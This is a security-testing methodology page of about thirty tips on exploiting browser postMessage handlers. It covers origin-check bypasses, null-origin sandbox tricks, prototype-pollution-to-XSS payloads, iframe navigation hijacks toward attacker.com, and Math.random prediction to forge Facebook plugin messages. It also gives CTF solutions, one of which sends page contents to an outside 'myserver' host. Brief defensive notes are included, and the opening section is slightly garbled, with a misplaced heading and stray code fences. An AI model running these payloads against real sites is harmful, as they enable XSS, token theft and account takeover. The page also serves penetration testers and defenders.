# postMessage — Tips

30 tips, payloads and methodology notes.

## Send **PostMessage**

**PostMessage** uses the following function to send a message:

```bash
targetWindow.postMessage(message, targetOrigin, [transfer]);
```

---

## loop until win.length == 1 (until the iframe is loaded)

win[0].postMessage('{"__proto__":{"isAdmin":True}}', '*')
```

`targetOrigin` can be `'*'` or an exact origin such as `https://company.com`. With an exact origin, the browser delivers the message only if the target window currently has that origin. With `'*'`, the message can be delivered regardless of the target window's current origin.
```

---

## loop until win.length == 1 (until the iframe is loaded) — Attacking iframe & wildcard in **targetOrigin**

As explained in [**this archived report**](https://web.archive.org/web/20230000000000id_/https://blog.geekycat.in/google-vrp-hijacking-your-screenshots/), if a page can be **framed** (no effective `X-Frame-Options` or CSP `frame-ancestors` protection) and sends a **sensitive message** with a wildcard `targetOrigin`, an attacker may navigate the iframe to an attacker-controlled origin and receive the message there.\
Note that if the page can be iframed but the **targetOrigin** is **set to a URL and not to a wildcard**, this **trick won't work**.

```html
<html>
   <iframe src="https://docs.google.com/document/ID" />
   <script>
      setTimeout(exp, 6000); //Wait 6s

      //Try to change the origin of the iframe each 100ms
      function exp(){
          setInterval(function(){
              window.frames[0].frame[0][2].location="https://attacker.com/exploit.html";
          }, 100);
      }
   </script>
```

---

## addEventListener exploitation

JavaScript uses **`addEventListener`** to register a handler that receives `message` events.\
A code similar to the following one will be used:

```javascript
window.addEventListener(
  "message",
  (event) => {
    if (event.origin !== "http://example.org:8080") return

    // ...
  },
  false
)
```

The handler first **checks the sender origin**. This is essential whenever received data drives a sensitive action, such as changing a password. Without a strict origin check, an attacker can make a victim page submit arbitrary message data to the handler.

---

## addEventListener exploitation — Enumeration

In order to **find event listeners** in the current page you can:

- **Search** the JS code for `window.addEventListener` and `$(window).on` (_JQuery version_)
- **Execute** in the developer tools console: `getEventListeners(window)`

![addEventListener exploitation - Enumeration: Execute in the developer tools console: getEventListeners(window)](<../../images/image (618) (1).png>)

- **Go to** _Elements --> Event Listeners_ in the developer tools of the browser

![addEventListener exploitation - Enumeration: Go to Elements -- Event Listeners in the developer tools of the browser](<../../images/image (396).png>)

- Use a **browser extension** such as [Posta](https://github.com/benso-io/posta) or [postMessage-tracker](https://github.com/fransr/postMessage-tracker). These extensions intercept and display messages.

---

## addEventListener exploitation — Origin check bypasses

- **Do not use `event.isTrusted` as sender authorization.** It indicates whether the browser dispatched the event rather than whether JavaScript called `dispatchEvent`; it does not prove that a `MessageEvent` came from a trusted origin or genuine user action. Validate `event.origin`, and where relevant `event.source`, instead.
- The use of **`indexOf()`** for origin validation in PostMessage events may be susceptible to bypassing. An example illustrating this vulnerability is:

  ```javascript
  "https://app-sj17.marketo.com".indexOf("https://app-sj17.ma")
  ```

- The **`search()`** method from `String.prototype.search()` is intended for regular expressions, not strings. Passing anything other than a regexp leads to implicit conversion to regex, making the method potentially insecure. This is because in regex, a dot (.) acts as a wildcard, allowing for bypassing of validation with specially crafted domains. For instance:

  ```javascript
  "https://www.safedomain.com".search("www.s.fedomain.com")
  ```

- The **`match()`** function, similar to `search()`, processes regex. If the regex is improperly structured, it might be prone to bypassing.
- The **`escapeHtml`** function is intended to sanitize inputs by escaping characters. However, it does not create a new escaped object but overwrites the properties of the existing object. This behavior can be exploited. Particularly, if an object can be manipulated such that its controlled property does not acknowledge `hasOwnProperty`, the `escapeHtml` won't perform as expected. This is demonstrated in the examples below:

  - Expected Failure:

    ```javascript
    result = u({
      message: "'\"<b>\\",
    })
    result.message // "&#39;&quot;&lt;b&gt;\"
    ```

  - Bypassing the escape:

    ```javascript
    result = u(new Error("'\"<b>\\"))
    result.message // "'"<b>\"
    ```

  In the context of this vulnerability, the `File` object is notably exploitable due to its read-only `name` property. This property, when used in templates, is not sanitized by the `escapeHtml` function, leading to potential security risks.

- The `document.domain` property in JavaScript can be set by a script to shorten the domain, allowing for more relaxed same-origin policy enforcement within the same parent domain.

---

## addEventListener exploitation — Substring scheme checks in message-to-navigation sinks

If a receiver does not validate `event.origin`, then checks only whether `event.data` **contains** `http:`/`https:` before assigning it to `location.href`, the substring check does not constrain the actual URL scheme. Start the value with `javascript:` and place the required substring after a JavaScript line comment; the browser executes the leading JavaScript URL in the receiver's origin.

```html
<iframe
  src="https://target.example/"
  onload="this.contentWindow.postMessage('javascript:print()//http:','*')">
</iframe>
```

Here, `http:` satisfies an `indexOf('http:') > -1` filter but is ignored as comment text. Exploitation requires a reference to the target window (for example, a frameable page or popup), an attacker-reachable listener, and a navigation sink that permits the `javascript:` URL.

---

## addEventListener exploitation — Origin-only trust + trusted relays

If a receiver only checks **`event.origin`** (e.g., trusts any `*.trusted.com`) you can often find a **"relay" page on that origin that echoes attacker-controlled params via `postMessage`** to a supplied `targetOrigin`/`targetWindow`. Examples include marketing/analytics gadgets that take query params and forward `{msg_type, access_token, ...}` to `opener`/`parent`. You can:

- **Open the victim page in a popup/iframe that has an `opener`** so its handlers register (many pixels/SDKs only attach listeners when `window.opener` exists).
- **Navigate another attacker window to the relay endpoint on the trusted origin**, populating message fields you want injected (message type, tokens, nonces).
- Because the message now comes **from the trusted origin**, origin-only validation passes and you can trigger privileged behaviors (state changes, API calls, DOM writes) in the victim listener.

Abuse patterns seen in the wild:

- Analytics SDKs (e.g., pixel/fbevents-style) consume messages like `FACEBOOK_IWL_BOOTSTRAP`, then **call backend APIs using a token supplied in the message** and include **`location.href` / `document.referrer`** in the request body. If you supply your own token, you can **read these requests in the token’s request history/logs** and exfil **OAuth codes/tokens** present in the URL/referrer of the victim page.
- Any relay that reflects arbitrary fields into `postMessage` lets you **spoof message types** expected by privileged listeners. Combine with weak input validation to reach Graph/REST calls, feature unlocks, or CSRF-equivalent flows.

Hunting tips: enumerate `postMessage` listeners that only check `event.origin`, then look for **same-origin HTML/JS endpoints that forward URL params via `postMessage`** (marketing previews, login popups, OAuth error pages). Stitch both together with `window.open()` + `postMessage` to bypass origin checks.

---

## addEventListener exploitation — e.origin == window.origin bypass

When embedding a web page within a **sandboxed iframe** using %%%%%%, it's crucial to understand that the iframe's origin will be set to null. This is particularly important when dealing with **sandbox attributes** and their implications on security and functionality.

By specifying **`allow-popups`** in the sandbox attribute, any popup window opened from within the iframe inherits the sandbox restrictions of its parent. This means that unless the **`allow-popups-to-escape-sandbox`** attribute is also included, the popup window's origin is similarly set to `null`, aligning with the iframe's origin.

Consequently, when a popup is opened under these conditions and a message is sent from the iframe to the popup using **`postMessage`**, both the sending and receiving ends have their origins set to `null`. This situation leads to a scenario where **`e.origin == window.origin`** evaluates to true (`null == null`), because both the iframe and the popup share the same origin value of `null`.

For more information **read**:

---

## addEventListener exploitation — Bypassing e.source

It's possible to check if the message came from the same window the script is listening in (specially interesting for **Content Scripts from browser extensions** to check if the message was sent from the same page):

```javascript
// If it’s not, return immediately.
if (received_message.source !== window) {
  return
}
```

You can force **`e.source`** of a message to be null by creating an **iframe** that **sends** the **postMessage** and is **immediately deleted**.

For more information **read:**

---

## addEventListener exploitation — Framing-protection bypass

These attacks often require placing the victim page in an `iframe`, but `X-Frame-Options` and CSP `frame-ancestors` can prevent framing.\
In those scenarios you can still use a less stealthy attack. You can open a new tab to the vulnerable web application and communicate with it:

```html
<script>
var w=window.open("<url>")
setTimeout(function(){w.postMessage('text here','*');}, 2000);
</script>
```

---

## addEventListener exploitation — Stealing message sent to child by blocking the main page

In the following page you can see how you could steal a **sensitive postmessage data** sent to a **child iframe** by **blocking** the **main** page before sending the data and abusing a **XSS in the child** to **leak the data** before it's received:

---

## addEventListener exploitation — Stealing message by modifying iframe location

If a frameable page contains another iframe, an attacker may be able to **change the child iframe's location**. If that child receives a `postMessage` sent with wildcard `targetOrigin`, navigating it to an attacker-controlled origin can expose the message:

---

## addEventListener exploitation — postMessage to Prototype Pollution and/or XSS

In scenarios where the data sent through `postMessage` is executed by JS, you can **iframe** the **page** and **exploit** the **prototype pollution/XSS** sending the exploit via `postMessage`.

A couple of **very good explained XSS though `postMessage`** can be found in [https://jlajara.gitlab.io/web/2020/07/17/Dom_XSS_PostMessage_2.html](https://jlajara.gitlab.io/web/2020/07/17/Dom_XSS_PostMessage_2.html)

Example of an exploit to abuse **Prototype Pollution and then XSS** through a `postMessage` to an `iframe`:

```html
<html>
  <body>
    <iframe
      id="idframe"
      src="http://127.0.0.1:21501/snippets/demo-3/embed"></iframe>
    <script>
      function get_code() {
        document
          .getElementById("iframe_victim")
          .contentWindow.postMessage(
            '{"__proto__":{"editedbymod":{"username":"<img src=x onerror=\\"fetch(\'http://127.0.0.1:21501/api/invitecodes\', {credentials: \'same-origin\'}).then(response => response.json()).then(data => {alert(data[\'result\'][0][\'code\']);})\\" />"}}}',
            "*"
          )
        document
          .getElementById("iframe_victim")
          .contentWindow.postMessage(JSON.stringify("refresh"), "*")
      }

      setTimeout(get_code, 2000)
    </script>
  </body>
</html>
```

For **more information**:

- Link to page about [**prototype pollution**](../deserialization/nodejs-proto-prototype-pollution/index.html)
- Link to page about [**XSS**](../xss-cross-site-scripting/index.html)
- Link to page about [**client side prototype pollution to XSS**](../deserialization/nodejs-proto-prototype-pollution/index.html#client-side-prototype-pollution-to-xss)

---

## addEventListener exploitation — Origin-derived script loading & supply-chain pivot (CAPIG case study)

`capig-events.js` only registered a `message` handler when `window.opener` existed. On `IWL_BOOTSTRAP` it checked `pixel_id` but stored `event.origin` and later used it to build `${host}/sdk/${pixel_id}/iwl.js`.

**Exploit (origin → script-src pivot):**
1. Get an opener: e.g., in Facebook Android WebView reuse `window.name` with `window.open(target, name)` so the window becomes its own opener, then post a message from a malicious iframe.
2. Send `IWL_BOOTSTRAP` from any origin to persist `host = event.origin` in `localStorage`.
3. Host `/sdk/<pixel_id>/iwl.js` on any CSP-allowed origin (takeover/XSS/upload on a whitelisted analytics domain). `startIWL()` then loads attacker JS in the embedding site (e.g., `www.meta.com`), enabling credentialed cross-origin calls and account takeover.

If direct opener control was impossible, compromising a third-party iframe on the page still allowed sending the crafted `postMessage` to the parent to poison the stored host and force the script load.

**Backend-generated shared script → stored XSS:** the plugin `AHPixelIWLParametersPlugin` concatenated user rule parameters into JS appended to `capig-events.js` (e.g., `cbq.config.set(...)`). Injecting breakouts like `"]}` injected arbitrary JS, creating stored XSS in the shared script served to all sites loading it.

---

## addEventListener exploitation — Predicting **`Math.random()`** callback tokens in postMessage bridges

When message validation uses a “shared secret” generated with `Math.random()` (e.g., `guid() { return "f" + (Math.random() * (1<<30)).toString(16).replace(".", "") }`) and the same helper also names plugin iframes, you can recover PRNG outputs and forge trusted messages:

- **Leak PRNG outputs via `window.name`:** The SDK auto-names plugin iframes with `guid()`. If you control the top frame, iframe the victim page, then navigate the plugin iframe to your origin (e.g., `window.frames[0].frames[0].location='https://attacker.com'`) and read `window.frames[0].frames[0].name` to obtain a raw `Math.random()` output.
- **Force more outputs without reloads:** Some SDKs expose a reinit path; in the FB SDK, firing `init:post` with `{xfbml:1}` forces `XFBML.parse()`, destroys/recreates the plugin iframe, and generates new names/callback IDs. Repeated reinit produces as many PRNG outputs as needed (note extra internal `Math.random()` calls for callback/iframe IDs, so solvers must skip intervening values).
- **Trusted-origin delivery via parameter pollution:** If a first-party plugin endpoint reflects an unsanitized parameter into the cross-window payload (e.g., `/plugins/feedback.php?...%23relation=parent.parent.frames[0]%26cb=PAYLOAD%26origin=TARGET`), you can inject `&type=...&iconSVG=...` while preserving the trusted `facebook.com` origin.
- **Predict the next callback:** Convert leaked iframe names back to floats in `[0,1)` and feed several values (even non-consecutive) into a V8 `Math.random` predictor (e.g., Z3-based). Generate the next `guid()` locally to forge the expected callback token.
- **Trigger the sink:** Craft the postMessage data so the bridge dispatches `xd.mpn.setupIconIframe` and injects HTML in `iconSVG` (e.g., URL-encoded `<img src=x onerror=...>`), achieving DOM XSS inside the hosting origin; from there, same-origin iframes (OAuth dialogs, arbiters, etc.) can be read.
- **Framing quirks help:** The chain requires framing. In some mobile webviews, `X-Frame-Options` may degrade to unsupported `ALLOW-FROM` when `frame-ancestors` is present, and “compat” parameters can force permissive `frame-ancestors`, enabling the `window.name` side channel.

#### Minimal forged message example

```javascript
// predictedFloat is the solver output for the next Math.random()
const callback = "f" + (predictedFloat * (1 << 30)).toString(16).replace(".", "")
const payload =
  callback +
  "&type=mpn.setupIconIframe&frameName=x" +
  "&iconSVG=%3cimg%20src%3dx%20onerror%3dalert(document.domain)%3e"
const fbMsg = `https://www.facebook.com/plugins/feedback.php?api_key&channel_url=https://staticxx.facebook.com/x/connect/xd_arbiter/?version=42%23relation=parent.parent.frames[0]%26cb=${encodeURIComponent(payload)}%26origin=https://www.facebook.com`
iframe.location = fbMsg // sends postMessage from facebook.com with forged callback
```

---

## Winning RCs with Iframes — Blocking gadgets

The original 2022 challenge used a **loose comparison** gadget:

```javascript
window.addEventListener("message", (e) => {
  if (e.data == "blob loaded") {
    $("#previewModal").modal()
  }
})
```

Because `==` coerces non-strings, a large `Uint8Array`/`ArrayBuffer` can make the parent spend noticeable time converting attacker-controlled data to a string:

```javascript
const buffer = new Uint8Array(1e7)
victim.postMessage(buffer, "*", [buffer.buffer])
```

Passing the `ArrayBuffer` in the **transfer list** transfers ownership and detaches it from the sender instead of copying its contents. Whether this produces a useful delay in the receiver remains browser-, size-, and gadget-dependent.

Recent Postviewer variants showed that **any attacker-controlled synchronous work reachable from the parent's `message` handler** can be enough. Examples worth hunting for are loops over attacker-controlled lengths or debug leftovers such as:

```javascript
window.onmessage = (e) => {
  if (e.data.type === "share") {
    for (let i = 0; i < e.data.files.length; i++) {
      // expensive per-file work
    }
  }

  if (e.data.slow) {
    for (let i = 0; i < e.data.slow; i++) {}
  }
}
```

So, when auditing, don't only look for a `==` coercion gadget: also look for loops over attacker-controlled `length` fields, debug leftovers, or any other synchronous path reachable **before** the sensitive `postMessage` is sent. Conceptually this abuses the same single-thread primitive used in [busy event loop XS-Leaks](../xs-search/README.md#busy-event-loop), but here the goal is to arm the malicious child before the parent resumes.

---

## Winning RCs with Iframes — Timing the race

The race window is usually only a few milliseconds, so use cheap synchronization signals before firing the slow gadget:

- Poll for `win.length === 1` / `frames.length > 0` to know when the child exists.
- Reuse a single popup/window across attempts to reduce navigation jitter.
- Tune small `setTimeout` delays empirically for the browser/hardware being attacked.
- If the victim uses wildcard `postMessage(..., "*")`, keep sending until the child payload is definitely installed.

---

## Winning RCs with Iframes — Popup / non-frameable variant

A useful 2025 evolution of the same idea appeared in **Postviewer v5²**. When the target page was **not frameable**, the race was still winnable from a **popup**. Instead of directly changing `iframe.location`, the attacker used a child/popup payload that **continuously reloads itself**, creating another `onload` just before the victim cleans up its listener:

```html
<script>
setTimeout(() => {
  location = URL.createObjectURL(
    new Blob([document.documentElement.innerHTML], { type: "text/html" })
  )
}, 150)
</script>
```

This turns the primitive into:

1. Open the target in a popup.
2. Get the victim to render a self-reloading attacker-controlled document.
3. Render a second payload whose only job is to install `onmessage` and leak the next secret.
4. Stall the opener/main page with one of the blocking gadgets above.
5. When the opener resumes, it may deliver the sensitive `postMessage` to the attacker payload **before** it processes the child's cleanup/ack message.

This is handy when you only control a `window.open()` flow, or when frame restrictions stop you from directly hijacking nested iframe locations.

---

## Defensive checks

The race only matters when a sensitive message is sent to a window whose document can become attacker-controlled. Use an exact `targetOrigin` instead of `"*"`, validate both `event.origin` and `event.source` on receipt, keep untrusted input away from synchronous pre-send handlers, and re-check the destination window's expected lifecycle before releasing a secret. These controls address the trust failure even if timing changes across browser versions.

---

## Iframes in SOP-1

This challenge by NDevTK and Terjanq requires exploiting an XSS in the following message handler; the original creator profiles are retained for attribution.

```javascript
const identifier = "4a600cd2d4f9aa1cfb5aa786"
onmessage = (e) => {
  const data = e.data
  if (e.origin !== window.origin && data.identifier !== identifier) return
  if (data.type === "render") {
    renderContainer.innerHTML = data.body
  }
}
```

The main page sanitizes its normal `data.body` flow with DOMPurify. To send attacker-controlled HTML to this handler, the challenge requires bypassing the `e.origin !== window.origin` check.

Let's see the solution they propose.

---

## Iframes in SOP-1 — SOP bypass 1 (e.origin === null)

When a document is embedded in an iframe whose sandbox flags omit `allow-same-origin`, it receives an opaque origin. Its serialized origin in messaging is `null`, so `<iframe sandbox="allow-scripts" src="https://so-xss.terjanq.me/iframe.php">` can force the condition used by this challenge.

If the page was **embeddable** you could bypass that protection that way (cookies might also need to be set to `SameSite=None`).

---

## Iframes in SOP-1 — SOP bypass 2 (window.origin === null)

When **`allow-popups`** is set, an opened popup inherits the sandbox restrictions unless `allow-popups-to-escape-sandbox` is also set. Opening the popup from this opaque-origin iframe therefore leaves the popup sandboxed with an opaque origin too.

---

## Iframes in SOP-1 — Challenge Solution

For this challenge, create the sandboxed iframe and use it to open `/iframe.php` in a popup. Because both compared origin strings are `null`, the attacker can send a payload that reaches the unsafe `innerHTML` assignment.

The first XSS obtains `identifier` and sends a second XSS payload back to the top page, which navigates to `/iframe.php`. For the second delivery, knowing `identifier` makes `data.identifier === identifier` true and satisfies the alternate side of the flawed check even though the sender origin no longer matches. The XSS then executes in the target origin. The complete payload and timing are retained below.

```html
<body>
  <script>
    f = document.createElement("iframe")

    // Needed flags
    f.sandbox = "allow-scripts allow-popups allow-top-navigation"

    // Second communication with /iframe.php (this is the top page relocated)
    // This will execute the alert in the correct origin
    const payload = `x=opener.top;opener.postMessage(1,'*');setTimeout(()=>{
      x.postMessage({type:'render',identifier,body:'<img/src/onerror=alert(localStorage.html)>'},'*');
    },1000);`.replaceAll("\n", " ")

    // Initial communication
    // Open /iframe.php in a popup, both iframes and popup will have "null" as origin
    // Then, bypass window.origin === e.origin to steal the identifier and communicate
    // with the top with the second XSS payload
    f.srcdoc = `
    <h1>Click me!</h1>
    <script>
      onclick = e => {
        let w = open('https://so-xss.terjanq.me/iframe.php');
        onmessage = e => top.location = 'https://so-xss.terjanq.me/iframe.php';
        setTimeout(_ => {
          w.postMessage({type: "render", body: "<audio/src/onerror=\\"${payload}\\">"}, '*')
        }, 1000);
      };
    <\/script>
    `
    document.body.appendChild(f)
  </script>
</body>
```

---

## Iframes in SOP-2

In the [**solution**](https://github.com/project-sekai-ctf/sekaictf-2022/tree/main/web/obligatory-calc/solution) for this [**challenge**](https://github.com/project-sekai-ctf/sekaictf-2022/tree/main/web/obligatory-calc)**,** [**@Strellic\_**]( proposes a similar method to the previous section. Let's check it.

In this challenge the attacker needs to **bypass** this:

```javascript
if (e.source == window.calc.contentWindow && e.data.token == window.token) {
```

If he does, he can send a **postmessage** with HTML content that is going to be written in the page with **`innerHTML`** without sanitation (**XSS**).

The way to bypass the **first check** is by making **`window.calc.contentWindow`** to **`undefined`** and **`e.source`** to **`null`**:

- **`window.calc.contentWindow`** is actually **`document.getElementById("calc")`**. You can clobber **`document.getElementById`** with **`<img name=getElementById />`**. The Sanitizer API proposal discusses DOM-clobbering considerations separately from ordinary markup sanitization.
  - Therefore, you can clobber **`document.getElementById("calc")`** with **`<img name=getElementById /><div id=calc></div>`**. Then, **`window.calc`** will be **`undefined`**.
  - Now, we need **`e.source`** to be **`undefined`** or **`null`** (because `==` is used instead of `===`, `null == undefined` is `true`). In the challenge's browser behavior, sending the message from an iframe and immediately removing that iframe causes the queued event's **`source`** to be observed as `null`; the serialized **`origin`** is a separate property.

```javascript
let iframe = document.createElement("iframe")
document.body.appendChild(iframe)
window.target = window.open("http://localhost:8080/")
await new Promise((r) => setTimeout(r, 2000)) // wait for page to load
iframe.contentWindow.eval(`window.parent.target.postMessage("A", "*")`)
document.body.removeChild(iframe) // the receiver observes e.source === null
```

In order to bypass the **second check** about token is by sending **`token`** with value `null` and making **`window.token`** value **`undefined`**:

- Sending `token` in the postMessage with value `null` is trivial.
- **`window.token`** is assigned by a `getCookie` function that reads **`document.cookie`**. Accessing cookies in this sandboxed opaque-origin context triggers an error in the challenge, leaving `window.token` as `undefined`.

The final solution by [**@terjanq**]( is the [**following**](https://gist.github.com/terjanq/0bc49a8ef52b0e896fca1ceb6ca6b00e#file-calc-html):

```html
<html>
  <body>
    <script>
      // Abuse "expr" param to cause a HTML injection and
      // clobber document.getElementById and make window.calc.contentWindow undefined
      open(
        'https://obligatory-calc.ctf.sekai.team/?expr="<form name=getElementById id=calc>"'
      )

      function start() {
        var ifr = document.createElement("iframe")
        // Create a sandboxed iframe, as sandboxed iframes will have origin null
        // this null origin will document.cookie trigger an error and window.token will be undefined
        ifr.sandbox = "allow-scripts allow-popups"
        ifr.srcdoc = `<script>(${hack})()<\/script>`

        document.body.appendChild(ifr)

        function hack() {
          var win = open("https://obligatory-calc.ctf.sekai.team")
          setTimeout(() => {
            parent.postMessage("remove", "*")
            // this bypasses the check if (e.source == window.calc.contentWindow && e.data.token == window.token), because
            // token=null equals to undefined and e.source will be null so null == undefined
            win.postMessage(
              {
                token: null,
                result:
                  "<img src onerror='location=`https://myserver/?t=${escape(window.results.innerHTML)}`'>",
              },
              "*"
            )
          }, 1000)
        }

        // this removes the iframe so e.source becomes null in postMessage event.
        onmessage = (e) => {
          if (e.data == "remove") document.body.innerHTML = ""
        }
      }
      setTimeout(start, 1000)
    </script>
  </body>
</html>
```

---

## Iframes in SOP-2 — 2025 Null-Origin Popups (TryHackMe - Vulnerable Codes)

A recent TryHackMe task (“Vulnerable Codes”) demonstrates how OAuth popups can be hijacked when the opener lives inside a sandboxed iframe that only allows scripts and popups. The iframe forces both itself and the popup into a `"null"` origin, so handlers checking `if (origin !== window.origin) return` silently fail because `window.origin` inside the popup is also `"null"`. Even though the browser still exposes the real `location.origin`, the victim never inspects it, so attacker-controlled messages glide through.

```javascript
const frame = document.createElement('iframe');
frame.sandbox = 'allow-scripts allow-popups';
frame.srcdoc = `
  <script>
    const pop = open('https://oauth.example/callback');
    pop.postMessage({ cmd: 'getLoginCode' }, '*');
  <\/script>`;
document.body.appendChild(frame);
```

Takeaways for abusing that setup:

- Handlers that compare `origin` with `window.origin` inside the popup can be bypassed because both evaluate to `"null"`, so forged messages look legitimate.
- A sandbox that grants `allow-popups` but omits `allow-same-origin` can propagate sandbox restrictions to a popup unless `allow-popups-to-escape-sandbox` is also present. Test the actual navigation and browser because the resulting origin and opener relationship depend on those flags.

---

## Iframes in SOP-2 — Source-nullification & frame-restriction bypasses

Industry writeups around CVE-2024-49038 highlight two reusable primitives for this page: (1) you can still interact with pages that set `X-Frame-Options: DENY` by launching them via `window.open` and posting messages once the navigation settles, and (2) you can brute-force `event.source == victimFrame` checks by removing the iframe immediately after sending a message so that the receiver only sees `null` in the handler.

```javascript
const probe = document.createElement('iframe');
probe.sandbox = 'allow-scripts';
probe.onload = () => {
  const victim = open('https://target-app/');
  setTimeout(() => {
    probe.contentWindow.postMessage(payload, '*');
    probe.remove();
  }, 500);
};
document.body.appendChild(probe);
```

Combine this with the DOM-clobbering trick above: once the receiver only sees `event.source === null`, any comparison against `window.calc.contentWindow` or similar collapses, letting you ship malicious HTML sinks through `innerHTML` again.

---

## Navigating Child Frames

Suppose an attacker can frame a page that is not protected by `X-Frame-Options` or CSP `frame-ancestors`, and that page contains a nested iframe. Cross-origin scripts cannot read the nested document, but browser cross-origin interfaces expose limited `Window` and `Location` access: `window.frames` can be read and a referenced window's location can be written.

This behavior can become a data-exposure primitive when the nested document receives sensitive data through `postMessage(..., "*")`. If the attacker navigates the intended receiving frame to an attacker-controlled origin before the message is sent, the wildcard `targetOrigin` allows the replacement document to receive the message. Both MDN and OWASP recommend specifying the exact expected origin rather than `*` whenever possible.

The same underlying race can involve a child, parent, or opener window when the attacker retains a window reference and the browser permits that particular cross-origin navigation. The critical conditions are control of the navigation timing and a sender that uses a wildcard or otherwise incorrect `targetOrigin`.

The following proof-of-concept structure is adapted from a Google VRP write-up. Frame indexes and navigation permissions vary with the document tree and browser behavior, so inspect the actual hierarchy rather than copying the indexes blindly.

```html
<!doctype html>
<html lang="en">
  <body>
    <iframe src="https://docs.google.com/document/ID"></iframe>
    <script>
      setTimeout(() => {
        // Retry because the nested frame may be created asynchronously.
        setInterval(() => {
          window.frames[0].frames[0].frames[2].location =
            "https://attacker.example/exploit.html"
        }, 100)
      }, 6000)
    </script>
  </body>
</html>
```

---

## Mitigation

- Send sensitive messages only with an exact `targetOrigin`.
- On receipt, validate both `event.origin` and, where appropriate, `event.source`.
- Prevent unauthorized framing with CSP `frame-ancestors` (and `X-Frame-Options` for legacy compatibility).

---

## postMessage hunting - tracker extension plus listener analysis

Identify web-messaging usage first: install fransr's postMessage-tracker Chrome extension (github.com/fransr/postMessage-tracker; Firefox fork by sumeet-darekar) - it flags every addEventListener('message', ...) listener on the page. Analyze each listener's code: if event.origin is not checked (or compared loosely) and the handler feeds event.data into DOM sinks, redirects, or privileged actions, any window can message it. Bug classes found this way: XSS, information disclosure, and authentication misconfigurations. Test by opening the page and dispatching crafted window.postMessage payloads from a controlled origin, matching the expected data shape the listener parses.

> Source: https://noobstain.medium.com/postmessage-security-e6c55ef1f1bd
